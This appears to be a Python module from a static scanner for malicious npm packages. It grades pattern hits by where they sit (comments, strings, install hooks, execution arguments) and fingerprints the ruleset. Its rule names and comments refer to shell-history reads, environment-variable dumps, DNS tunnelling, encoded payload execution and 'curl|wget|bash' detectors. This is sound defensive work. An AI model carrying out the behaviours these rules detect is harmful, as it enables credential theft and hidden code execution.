_IDENTIFIER = re.compile(r"[A-Za-z_$][\w$]*")


def _closing_paren(content: str, start: int, limit: int = 2000) -> int:
    """The site of the `)` that matches the `(` right before `start`. If not found, the end within `limit`."""

    depth = 1
    end = min(len(content), start + limit)
    for index in range(start, end):
        char = content[index]
        if char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
            if depth == 0:
                return index
    return end


def _encoded_exec_text_origin(content: str, candidate: BroadCandidate) -> str:
    """Origin of the decode target as seen from text without a syntax tree: the key of `_ENCODED_PAYLOAD_GRADES`.

    If the execution call text is inside a string, `string`. If the decode text (a long literal or `Buffer.from(…, 'base64')`) is inside the execution
    argument, or inside a statement that assigns to the name of the execution argument (one hop), they are considered linked. If not
    linked, `unlinked`. If linked, `literal` when the decode target starts with a quote and has no template interpolation,
    otherwise `runtime`.
    """

    if candidate.primary_in_string:
        return "string"
    if not candidate.supporting_spans:
        return "unlinked"
    span = candidate.supporting_spans[0]
    args_start = candidate.match.end()
    args_end = _closing_paren(content, args_start)
    linked = args_start <= span.start < args_end
    if not linked:
        lo = candidate.window_start or 0
        hi = candidate.window_end if candidate.window_end is not None else len(content)
        names = set(_IDENTIFIER.findall(content[args_start:args_end]))
        for name in names:
            for match in re.finditer(_ASSIGNED_NAME.format(re.escape(name)), content[lo:hi]):
                statement_start = lo + match.end()
                ends = [
                    position
                    for position in (
                        content.find(";", statement_start, statement_start + 600),
                        content.find("\n", statement_start, statement_start + 600),
                    )
                    if position >= 0
                ]
                statement_end = min(ends) if ends else statement_start + 600
                if statement_start <= span.start < statement_end:
                    linked = True
                    break
            if linked:
                break
    if not linked:
        return "unlinked"
    supporting = content[span.start : span.end]
    if supporting[:1] in "'\"`":
        return "literal"
    data = supporting.split("(", 1)[1].lstrip() if "(" in supporting else ""
    first = data.split(",", 1)[0]
    if data[:1] in "'\"`" and "${" not in first:
        return "literal"
    return "runtime"


# Is the package install command at a shell command position? That means the start of a line or
# after a command separator (`&&`, `;`, `|`, `(`, `$(`, etc.),
# with only `sudo`-style words and environment variable assignments allowed before it.
_SHELL_SEPARATOR = re.compile(r"&&|\|\||[;|(`]|\$\(|\b(?:then|do|else)\b")
_SHELL_COMMAND_PREFIX = re.compile(
    r"(?:(?:sudo|exec|command|nohup|time|env)\s+|[A-Za-z_][A-Za-z0-9_]*=\S*\s+)*\Z"
)
# Is the string an argument of an execution function, or of shell `-c` or `eval`? Judged by the
# character before the opening quote.
_EXEC_BEFORE_STRING = re.compile(
    r"(?:\b(?:system|exec|execSync|execa|execaSync|spawn|spawnSync|execFile|execFileSync|run|call"
    r"|check_call|check_output|Popen|getoutput|getstatusoutput|shell)\s*\(\s*\[?\s*"
    r"|(?:^|\s)(?:-c|eval)\s+)\Z"
)


# The value position of an install hook key in a JSON object: `"postinstall": "…"` in the
# `scripts` of package.json. Up to the opening quote.
_JSON_INSTALL_HOOK_KEY = re.compile(r'"(?:' + "|".join(INSTALL_SCRIPT_KEYS) + r')"\s*:\s*\Z')


def _install_command_site(content: str, start: int) -> bool:
    """Is the install command text, seen without a syntax tree, at a place where it is executed? Shell, Python script or inline command.

    If a `#` after whitespace on the same line is outside quotes, it is a comment. If inside quotes, it is a command only when that string is an argument of an
    execution function (`os.system(`, `execSync(`, etc.) or of shell `-c`; it is not `echo "…"`, `print('…')` or
    an error message. The value of an install hook key in JSON (`preinstall`, `install`, `postinstall`, `prepare`) is
    treated as a shell command and the same rule is applied again inside the value. Other script keys such as `prebuild` and `test`, and
    `description`, are not commands. Outside quotes, it must be at a shell command position.
    """

    line_start = content.rfind("\n", 0, start) + 1
    before = content[line_start:start]
    comment, quote, quote_start = _line_quote_state(content, start)
    if comment:
        return False
    if quote is not None:
        opening = content[line_start:quote_start]
        if quote == '"' and _JSON_INSTALL_HOOK_KEY.search(opening):
            # The value is a shell command, so check again inside the value whether it
            # is at a command position (a notice like `echo '…'` is not).
            command = content[quote_start + 1 : start].replace('\\"', '"')
            return _install_command_site(command, len(command))
        return bool(_EXEC_BEFORE_STRING.search(opening))
    segment = _SHELL_SEPARATOR.split(before)[-1]
    return bool(_SHELL_COMMAND_PREFIX.match(segment.lstrip()))


# Descriptive names of the site classes. If one site falls into several classes, the earliest in
# this order is written.
_SITE_LABELS = {
    SiteClass.COMMENT: "comment",
    SiteClass.DOC: "help or example string",
    SiteClass.LIST: "list",
    SiteClass.REGEX: "regex literal",
    SiteClass.STRING: "string data",
}
# A class for tracing whether the value is actually used: string value sites. Comments and object
# keys are not values, so there is nothing to trace.
_VALUE_SITES = frozenset({SiteClass.DOC, SiteClass.LIST, SiteClass.STRING})


@dataclass(frozen=True, slots=True)
class Site:
    """Result of `site_class`: the classes the match site belongs to and their evidence."""

    classes: frozenset[SiteClass] = frozenset()
    # The value is an execution or send argument, or it goes to execution, sending or a file
    # read, or where it goes could not be traced. Not lowered.
    sink: bool = False
    # Object keys within `LIST`.
    object_key: bool = False


def _value_unused(content: str, start: int, importers: ModuleImporters | None) -> bool:
    """Is the string value at `start` unused? Check the same file and, if it was exported, one hop into the files of the same package that import it.

    False if it goes to execution, network or a file read, if tracing gets blocked, or if the importing files are unknown.
    """

    from hyena_sast import npm_jsast as jsast

    use = jsast.string_value_use(content, start)
    if use is jsast.ValueUse.UNUSED:
        return True
    if use is not jsast.ValueUse.EXPORTED or importers is None:
        return False
    sources = importers()
    if sources is None:
        return False
    return all(
        jsast.imported_value_use(source, specifiers) is jsast.ValueUse.UNUSED
        for source, specifiers in sources
    )


_IPV4_ADDRESS = re.compile(r"(?:\d{1,3}\.){3}\d{1,3}")
# Only this many other sites of the same address are examined. Beyond that, it is treated as used.
_MAX_ADDRESS_REUSES = 20


def _own_span(content: str, candidate: BroadCandidate, *, javascript: bool) -> tuple[int, int]:
    """Range of the string literal that contains the match (opening quote to closing quote). If outside a string, the match range."""

    start, end = candidate.match.span()
    if javascript:
        opening = candidate.string_start
    else:
        _, quote, quote_start = _line_quote_state(content, start)
        opening = quote_start if quote is not None else None
    if opening is None:
        return start, end
    return opening, max(end, _closing_quote(content, opening))


def _js_reuse_unused(content: str, offset: int, importers: ModuleImporters | None) -> bool:
    """Is the JS site at `offset` (another site of the same address) unused? A comment, a regex, or an unused string value."""

    from hyena_sast import npm_jsast as jsast

    if jsast.classify(content, offset).comment:
        return True
    syntax = jsast.data_site_syntax(content, offset)
    if not syntax.known or syntax.sink_argument or syntax.request_argument:
        return False
    if syntax.regex:
        return True
    return syntax.string and _value_unused(content, offset, importers)


def _address_used_elsewhere(
    content: str,
    candidate: BroadCandidate,
    *,
    javascript: bool,
    importers: ModuleImporters | None,
) -> bool:
    """For IP address rules, is the IP of the match used at another site in the same file? That is, a real request sent to an address found in output text.

    The IP rule only matches sites with `http://`, so other sites such as `hostname: '<IP>'` do not become candidates. If that site is not
    a comment, a regex or an unused data site (including when it cannot be determined), it is treated as used. Domain rules treat a domain
    at another site as a candidate in itself, so it is not checked here.
    """

    if candidate.pattern.ioc is not IocType.IP:
        return False
    start, end = candidate.match.span()
    found = _IPV4_ADDRESS.search(content, start, end)
    if found is None:
        return False
    own_start, own_end = _own_span(content, candidate, javascript=javascript)
    reuse = re.compile(r"(?<![\w.])" + re.escape(found.group(0)) + r"(?!\w|\.\d)")
    seen = 0
    for other in reuse.finditer(content):
        if own_start <= other.start() <= own_end:
            continue
        seen += 1
        if seen > _MAX_ADDRESS_REUSES:
            return True
        if javascript:
            if not _js_reuse_unused(content, other.start(), importers):
                return True
            continue
        comment, quote, _ = _line_quote_state(content, other.start())
        if comment or (quote is not None and _text_doc_site(content, other.start(), other.end())):
            continue
        return True
    return False


def site_class(
    content: str,
    candidate: BroadCandidate,
    *,
    javascript: bool,
    verify_ast: bool,
    importers: ModuleImporters | None = None,
    site_text: str | None = None,
) -> Site:
    """Classify the match site: return the class only when the site looks like a data site and is actually unused.

    Shell and Python text: a `#` comment on the same line, `echo`, `printf` and `print` output strings, and CLI helper `help=` arguments. Quotes and
    comments are read from `site_text` (the original before notices were masked) when it exists.
    For IP address rules, if the same address is used at another site in the same file (such as a request host), it is not lowered.
    JS: checked only when a full syntax tree exists (files over 4MiB are not checked, because the text shape can be chosen by an attacker). For a string,
    the characters around the opening quote found by the lexer tell whether it is a help or notice string, and the syntax tree tells whether it is a list element or an object key. For a string
    value site, trace whether the value goes, through a name, a property, a function argument or one hop of a module export, to execution, network or a file read.
    If it goes there, or tracing fails, `sink`.
    """

    start, end = candidate.match.span()
    if not javascript:
        text = content if site_text is None else site_text
        comment, quote, _ = _line_quote_state(text, start)
        if comment:
            text_site = Site(frozenset({SiteClass.COMMENT}))
        elif quote is not None and _text_doc_site(text, start, end):
            text_site = Site(frozenset({SiteClass.DOC}))
        else:
            return Site()
        if _address_used_elsewhere(text, candidate, javascript=False, importers=None):
            return Site(sink=True)
        return text_site

    pattern = candidate.pattern
    if not verify_ast or len(content) > _LARGE_SOURCE_CHARS:
        return Site()
    # A match outside a string is looked at only for a rule that lowers in a list, or a
    # high-confidence rule that lowers in a regex literal (`curl|wget|bash` in a
    # detector's regex). Looking at every non-string match of the regex-lowering exfil rules made
    # one 500-file package take minutes instead of seconds.
    regex_rule = (
        SiteClass.REGEX in pattern.data_sites and pattern.tier is SignalTier.HIGH_CONFIDENCE
    )
    if (
        not candidate.primary_in_string
        and SiteClass.LIST not in pattern.data_sites
        and not regex_rule
    ):
        return Site()
    from hyena_sast import npm_jsast as jsast

    syntax = jsast.data_site_syntax(content, start)
    if not syntax.known:
        return Site()
    # For address rules, an argument of a network call is a place where data is sent.
    request = syntax.request_argument and pattern.tier is SignalTier.EXFIL
    if syntax.sink_argument or request:
        return Site(sink=True)
    classes: set[SiteClass] = set()
    if syntax.regex:
        classes.add(SiteClass.REGEX)
    if syntax.object_key:
        classes.add(SiteClass.LIST)
    if syntax.string:
        classes.add(SiteClass.STRING)
        if syntax.list_element:
            classes.add(SiteClass.LIST)
        if candidate.string_start is not None and _doc_string(
            content, candidate.string_start, start
        ):
            classes.add(SiteClass.DOC)
    if (
        syntax.string
        and classes & pattern.data_sites & _VALUE_SITES
        and not _value_unused(content, start, importers)
    ):
        return Site(sink=True)
    if classes & pattern.data_sites and _address_used_elsewhere(
        content, candidate, javascript=True, importers=importers
    ):
        return Site(sink=True)
    return Site(frozenset(classes), object_key=syntax.object_key)


# File size above which no syntax tree is built (same value as `npm_jsast._MAX_PARSE_BYTES`,
# estimated in characters).
_LARGE_SOURCE_CHARS = 4 * 1024 * 1024


def _string_data_grade(
    content: str,
    candidate: BroadCandidate,
    *,
    javascript: bool,
    verify_ast: bool,
    allow_partial_ast: bool,
) -> SiteGrade | None:
    """Rule that lowers the grade inside string and regex literals (`LOWERS_IN_DATA`, formerly `lowers_in_data`). String values that go to shell execution are kept."""

    pattern = candidate.pattern
    if not (verify_ast and javascript and candidate.primary_in_string):
        return None
    from hyena_sast import npm_jsast as jsast

    kind = jsast.classify_candidate(
        content, candidate.match.start(), allow_partial=allow_partial_ast
    )
    if kind.sink_argument or not (kind.string or kind.regex):
        return None
    if kind.string and jsast.string_value_reaches_shell(content, candidate.match.start()):
        return SiteGrade(
            f"{pattern.description}: a string value goes through a variable, array, or function argument into a shell execution call"
        )
    where = "string data" if kind.string else "regex literal"
    return SiteGrade(
        f"{pattern.description}: {where} inside, not confirmed to lead to execution",
        lowered=True,
    )


def _site_grade(
    content: str,
    candidate: BroadCandidate,
    *,
    javascript: bool,
    verify_ast: bool,
    allow_partial_ast: bool,
    importers: ModuleImporters | None = None,
    site_text: str | None = None,
    lower_data_sites: bool = True,
) -> SiteGrade | None:
    pattern = candidate.pattern
    if pattern.data_sites == LOWERS_IN_DATA:
        grade = _string_data_grade(
            content,
            candidate,
            javascript=javascript,
            verify_ast=verify_ast,
            allow_partial_ast=allow_partial_ast,
        )
        if grade is not None:
            return grade
    shape = pattern.site_grade(content, candidate.match) if pattern.site_grade else None
    if (
        not pattern.data_sites
        or pattern.data_sites == LOWERS_IN_DATA
        or (shape is not None and shape.lowered)
        or not lower_data_sites
    ):
        return shape
    site = site_class(
        content,
        candidate,
        javascript=javascript,
        verify_ast=verify_ast,
        importers=importers,
        site_text=site_text,
    )
    if site.sink:
        return shape
    matched = [kind for kind in _SITE_LABELS if kind in site.classes and kind in pattern.data_sites]
    if not matched:
        return shape
    label = (
        "object key"
        if matched[0] is SiteClass.LIST and site.object_key
        else _SITE_LABELS[matched[0]]
    )
    description = shape.description if shape is not None else pattern.description
    if javascript:
        # For value sites, record how far the usage was traced. An object key is not a
        # value.
        scope = (
            ""
            if site.object_key and matched[0] is SiteClass.LIST
            else ", not used for execution, sending, or file reads in the same file or in files it loads one hop away"
        )
        return SiteGrade(f"{description}: {label} inside{scope}", lowered=True)
    return SiteGrade(f"{description}: {label} inside", lowered=True)


def scan_content_for_patterns(
    content: str,
    *,
    javascript: bool = False,
    verify_ast: bool = True,
    allow_partial_ast: bool = False,
    site_text: str | None = None,
    lower_data_sites: bool = True,
) -> list[PatternHit]:
    """Find pattern hits in the content. Only the first hit per pattern is recorded.

    `site_text` is the original text before masking (same length) when `content` is a copy with notices masked. Comment and quote
    sites in shell text are read from the original. If `lower_data_sites` is False, grades are not lowered by the data-site check (`Pattern.data_sites`).

    **Comments are excluded from matching.** They are not executed, so there is no reason for a rule to fire.
    Strings are excluded only for rules with `ignore_strings` on.

    Masking uses same-length whitespace, so **offsets and line numbers match the original**.
    Evidence locations do not drift. The original `content` is left intact so later stages (DAST, LLM)
    can read even the comments.
    """

    candidates = scan_content_for_candidates(content, javascript=javascript)
    return select_pattern_hits(
        content,
        candidates,
        javascript=javascript,
        verify_ast=verify_ast,
        allow_partial_ast=allow_partial_ast,
        site_text=site_text,
        lower_data_sites=lower_data_sites,
    )


# Do not look at candidates without limit. A bundled CLI can have thousands of matches for one
# rule, and querying the AST each time stalls the scan. The real sink argument is within the first
# few.
_MAX_CANDIDATES = 50

# Candidates **rejected** by the window check are not caught by the limit above -- the consuming
# side counts only what
# `_windowed` yields. So on a file where the window never matches, the matches of the first regex
# are all
# scanned to the end of the file. On a large bundle it can take so long that it never finishes,
# so the number of scans itself is capped.
_MAX_WINDOW_PROBES = 2000


def _without_history_members(candidates, source):
    """A JS object's .history is not a shell-history filename.

    Filter before the retained-candidate cap so many browser accesses cannot
    hide a later real file read. At the proof budget, retain remaining candidates
    conservatively rather than silently dropping an unexamined suffix.
    """

    from hyena_sast import npm_jsast as jsast

    for index, data in enumerate(candidates):
        match = data[0]
        if (
            index < _MAX_WINDOW_PROBES
            and match.group(0) == ".history"
            and jsast.is_member_property(source, match.start() + 1, "history")
        ):
            continue
        yield data


def _without_local_exec_names(candidates, source):
    """Drop a bare `exec(` or `spawn(` if it is a definition or a call to a function or parameter defined in the same file.

    A bundle's `function exec(…)`, `fails(function (exec) { … exec() … })` and a class method `exec(sql) {…}` are
    not child process execution. Imported names, unknown names and files that could not be parsed are kept. Candidates after `_MAX_WINDOW_PROBES`
    is exceeded are kept without checking.
    """

    from hyena_sast import npm_jsast as jsast

    for index, data in enumerate(candidates):
        match = data[0]
        bare = _BARE_CHILD_PROCESS_NAME.fullmatch(match.group(0))
        if (
            bare is not None
            and index < _MAX_WINDOW_PROBES
            and jsast.is_local_callable_name(source, match.start(), bare.group(1))
        ):
            continue
        yield data


def _without_runtime_mode_guards(candidates, source):
    from hyena_sast import npm_jsast as jsast

    for index, data in enumerate(candidates):
        if index < _MAX_WINDOW_PROBES and jsast.is_runtime_mode_guard(source, data[0].start()):
            continue
        yield data


_MESSAGING_JOIN_FLAG = "hardcoded-messaging-auto-join"


def _with_bound_join_targets(raw_candidates, pattern, content, original):
    """If there is no target literal in the window, keep as candidates subscription queries whose target is a value written in the code through binding, decoding or a one-hop call."""

    produced = False
    for data in raw_candidates:
        produced = True
        yield data
    if produced:
        return
    from hyena_sast.npm_observations import hardcoded_follow_spans

    spans = hardcoded_follow_spans(original)
    if not spans:
        return
    for probes, candidate in enumerate(pattern.all_of[0].finditer(content)):
        if probes >= _MAX_WINDOW_PROBES:
            return
        if any(start <= candidate.start() < end for start, end in spans):
            yield candidate, (), (), None, None


def _collect_masked_candidates(
    default_text: str,
    string_masked: str,
    original: str | None = None,
    *,
    javascript: bool = False,
    filter_mode_guards: bool = False,
) -> list[BroadCandidate]:
    """Collects per-rule candidates and the supporting spans of compound rules in one pass."""

    candidates_out: list[BroadCandidate] = []
    for pattern in PATTERNS:
        if pattern.skip_javascript and javascript:
            continue
        if pattern.javascript_only and not javascript:
            continue
        content = string_masked if pattern.ignore_strings else default_text
        global_code_matches = tuple(
            expression.search(string_masked) for expression in pattern.code_all_of
        )
        if pattern.code_all_of and not all(global_code_matches):
            continue
        if pattern.all_of:
            # All regexes must match, and the evidence location uses the first one.
            global_matches = tuple(expression.search(content) for expression in pattern.all_of)
            # Even when only the subscribe call exists and the target literal is not
            # in the file, a board that finds the target by decoding or binding is
            # checked.
            bound_join_only = (
                not all(global_matches)
                and bool(global_matches[0])
                and javascript
                and original is not None
                and pattern.id == _MESSAGING_JOIN_FLAG
            )
            if not all(global_matches) and not bound_join_only:
                continue
            within = pattern.within
            if bound_join_only:
                raw_candidates = iter(())
            elif within is None:
                raw_candidates = (
                    (
                        candidate,
                        tuple(global_matches[1:]),
                        global_code_matches,
                        None,
                        None,
                    )
                    for candidate in pattern.all_of[0].finditer(content)
                )
            else:
                # Take a window centered on each match of the first regex, and
                # keep as candidates only the places where all the others match
                # inside it. If there is none, the pieces are merely "in the same
                # file".
                def _windowed(
                    pattern=pattern,
                    content=content,
                    string_masked=string_masked,
                    within=within,
                ):
                    for probes, candidate in enumerate(pattern.all_of[0].finditer(content)):
                        if probes >= _MAX_WINDOW_PROBES:
                            return
                        lo = max(0, candidate.start() - within)
                        hi = candidate.end() + within
                        window = content[lo:hi]
                        code_window = string_masked[lo:hi]
                        supporting = tuple(
                            expression.search(window) for expression in pattern.all_of[1:]
                        )
                        code_supporting = tuple(
                            expression.search(code_window) for expression in pattern.code_all_of
                        )
                        if all(supporting) and all(code_supporting):
                            yield candidate, supporting, code_supporting, lo, hi

                raw_candidates = _windowed()
        else:
            # __post_init__ guarantees exactly one of match/all_of.
            assert pattern.match is not None
            raw_candidates = (
                (candidate, (), global_code_matches, None, None)
                for candidate in pattern.match.finditer(content)
            )

        if javascript and pattern.id == "reads-shell-history":
            raw_candidates = _without_history_members(raw_candidates, original or default_text)
        if javascript and pattern.id == "child-process-spawn":
            raw_candidates = _without_local_exec_names(raw_candidates, original or default_text)
        if javascript and filter_mode_guards and pattern.id == "reads-env-vars":
            raw_candidates = _without_runtime_mode_guards(raw_candidates, original or default_text)

        # ⚠️ **Do not judge a rule by its first match alone.** If only one is
        # taken with `search()`, checked, and the whole rule is discarded when it is
        # filtered out, a guidance
        # string near the front of a bundle ("Run npm install ...") hides a real
        # `exec("npm install ...")`
        # further back. The same goes for `reject` -- one trusted-host URL covers a
        # malicious
        # destination that comes later.
        # Only rules that need to check later candidates keep up to 50. For ordinary rules
        # the first valid
        # match settles the result, so no unnecessary match objects are created on a large
        # bundle.
        candidate_limit = (
            _MAX_CANDIDATES
            if pattern.string_needs_sink
            or pattern.data_sites
            or pattern.site_grade is not None
            or pattern.reject is not None
            or pattern.id
            in {
                "dns-tunneling",
                "obfuscated-literal-execution",
                "encoded-payload-execution",
                "obfuscated-identifiers",
            }
            else 1
        )
        if javascript and original is not None and pattern.id == _MESSAGING_JOIN_FLAG:
            raw_candidates = _with_bound_join_targets(raw_candidates, pattern, content, original)
        for index, candidate_data in enumerate(raw_candidates):
            if index >= candidate_limit:
                break
            candidate, supporting, code_supporting, lo, hi = candidate_data
            if pattern.reject and pattern.reject(candidate.group(0)):
                continue
            # re.Match gives offsets relative to the window string, so map them back
            # to the original range.
            base = lo or 0
            supporting_spans = tuple(
                CandidateSpan(base + match.start(), base + match.end())
                for match in supporting
                if match is not None
            )
            code_supporting_spans = tuple(
                CandidateSpan(base + match.start(), base + match.end())
                for match in code_supporting
                if match is not None
            )
            primary_in_string = bool(
                original is not None
                and string_masked[candidate.start() : candidate.end()]
                != default_text[candidate.start() : candidate.end()]
            )
            string_start = (
                _string_open(default_text, string_masked, candidate.start())
                if primary_in_string and pattern.data_sites
                else None
            )
            candidates_out.append(
                BroadCandidate(
                    pattern=pattern,
                    match=candidate,
                    supporting_spans=supporting_spans,
                    code_supporting_spans=code_supporting_spans,
                    window_start=lo,
                    window_end=hi,
                    primary_in_string=primary_in_string,
                    string_start=string_start,
                )
            )
    return candidates_out


# Upper limit for walking backward to find the opening quote. A match inside a string longer than
# this is treated as having an unknown site.
_STRING_OPEN_LOOKBACK = 256 * 1024


def _string_open(default_text: str, string_masked: str, start: int) -> int | None:
    """If the `start` character is inside a string, the site of that string's opening quote.

    The lexer covers the inside of strings with same-length whitespace and leaves the quotes. In the covered copy, the first character before `start` after
    skipping whitespace is the opening quote if it is the same quote as in the original.
    """

    if start >= len(string_masked) or string_masked[start] == default_text[start]:
        return None
    lo = max(0, start - _STRING_OPEN_LOOKBACK)
    head = string_masked[lo:start].rstrip(" \n")
    if not head:
        return None
    index = lo + len(head) - 1
    char = string_masked[index]
    return index if char in "'\"`" and default_text[index] == char else None


def patterns_config_hash() -> str:
    """Fingerprint of the pattern set. Kept as Verdict provenance to trace which ruleset produced a result."""

    digest = hashlib.sha256()
    # Syntax-role filtering changes emitted evidence even when regexes do not.
    digest.update(
        b"history-member-v1/runtime-mode-guard-v1/powershell-command-argument-v4/dns-binding-v2"
        b"/encoded-payload-link-v1/env-dump-network-flow-v5/read-wrapper-sink-v1"
        b"/encoded-payload-origin-v2/obfuscation-bundle-range-v2/domain-flow-grade-v2"
        b"/install-command-site-v3/collector-help-text-v3/development-entry-v4/entry-case-fallback-v1"
        b"/body-credential-destructure-v1\0"
    )
    for pattern in PATTERNS:
        expressions = (
            [(pattern.match.pattern, pattern.match.flags)]
            if pattern.match
            else [(expression.pattern, expression.flags) for expression in pattern.all_of]
        )
        code_expressions = [
            (expression.pattern, expression.flags) for expression in pattern.code_all_of
        ]
        reject = pattern.reject.__code__ if pattern.reject else None
        reject_globals = (
            tuple(
                (name, value.pattern, value.flags)
                for name in reject.co_names
                if isinstance(
                    value := pattern.reject.__globals__.get(name),
                    re.Pattern,
                )
            )
            if pattern.reject and reject
            else ()
        )
        components = (
            pattern.id,
            pattern.tier.value,
            pattern.severity.value,
            pattern.confidence,
            pattern.description,
            expressions,
            pattern.mitre,
            pattern.ioc.value if pattern.ioc else None,
            # Changing the axis alone changes results, so it must go into the hash --
            # otherwise it is recorded with the same hash as earlier
            # results and reproducibility breaks.
            pattern.escalates_outside_install,
            pattern.within,
            # The axis that decides the grade from the site. Function bodies are
            # covered by the board names below.
            tuple(sorted(pattern.data_sites)),
            pattern.site_grade.__qualname__ if pattern.site_grade else None,
            code_expressions,
            pattern.ignore_strings,
            pattern.string_needs_sink,
            (pattern.sink_free.pattern, pattern.sink_free.flags) if pattern.sink_free else None,
            (pattern.keeps_grade_with.pattern, pattern.keeps_grade_with.flags)
            if pattern.keeps_grade_with
            else None,
            pattern.scored,
            pattern.skip_javascript,
            pattern.javascript_only,
            (reject.co_code.hex(), reject.co_consts, reject.co_names) if reject else None,
            reject_globals,
        )
        digest.update(repr(components).encode())
        digest.update(b"\0")
    # Definitions of bare `exec(` and `spawn(` names and filtering out calls to functions
    # defined in the same file (`_without_local_exec_names`).
    digest.update(b"child-process-local-name-v1\0")
    # Boards that decide the grade from the match site, and package-level signals. They change
    # outside the rule definitions, so they are recorded by board name.
    digest.update(
        b"data-site-class-v3/collector-address-shape-v6/agent-hook-session-exfil-v3"
        b"/messaging-join-bound-target-v1/string-array-wrapper-v1"
        b"/observations-recentmal-v1/dependency-source-shape-v1\0"
    )
    return digest.hexdigest()[:16]
